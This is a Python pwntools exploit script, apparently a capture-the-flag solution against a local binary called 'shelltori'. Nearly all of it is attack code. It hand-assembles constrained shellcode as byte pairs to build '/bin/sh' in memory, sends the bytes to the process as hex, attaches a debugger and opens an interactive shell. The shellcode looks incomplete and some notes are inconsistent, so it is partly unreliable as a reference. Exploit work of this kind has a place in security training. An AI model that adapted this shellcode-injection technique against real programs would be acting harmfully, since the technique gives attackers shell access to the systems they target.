import itertools
from typing import Iterable, Generator, List




from pwn import *

elf = context.binary = ELF("shelltori")


p = process(aslr=False)






payload = flat([
    b'\x0c\xc6',
    [
        [
            b'e[',
            b'\xb7v'
        ]
        for i in range(38)        
    ],
    b'eT', # push rsp
    b'I\x90',
    b'\x0c\xc6'
    b'e[', # pop rbx
])

binsh = flat([
    b'\xb2/', # set dl = '/'
    b'\xff\xf0',
    b'\x0c\xc6',
    b'eR', # push rdx
    b'$F',
    b'eX', # pop rax
    b'\x8c\xc6',
    b'eP',
    b'\x0c\xc3',
    b'0\x03', # mov [rbx], al
    
    b'4@',

    b',\xc0', # sub rax to set al = 'b'
    b'0\x03', # mov [rbx], al    

    
])

payload = payload + binsh

prev = 0





for i in bytearray(payload):
    print(hex(i)[2:].zfill(2))
    p.sendline(hex(i)[2:])
    
    assert prev == i >> 4
    prev = i & 0xf
    # print(hex(i)[2:])


gdb.attach(p,"""
# b *main+188
b *0x000055555555530e
""")

"""
rax = 15
rdi = addr of /bin/sh
rsi = 0
rdx = 0
syscall


arb change memory
syscall
"""


p.sendline(p8(0))
p.interactive()
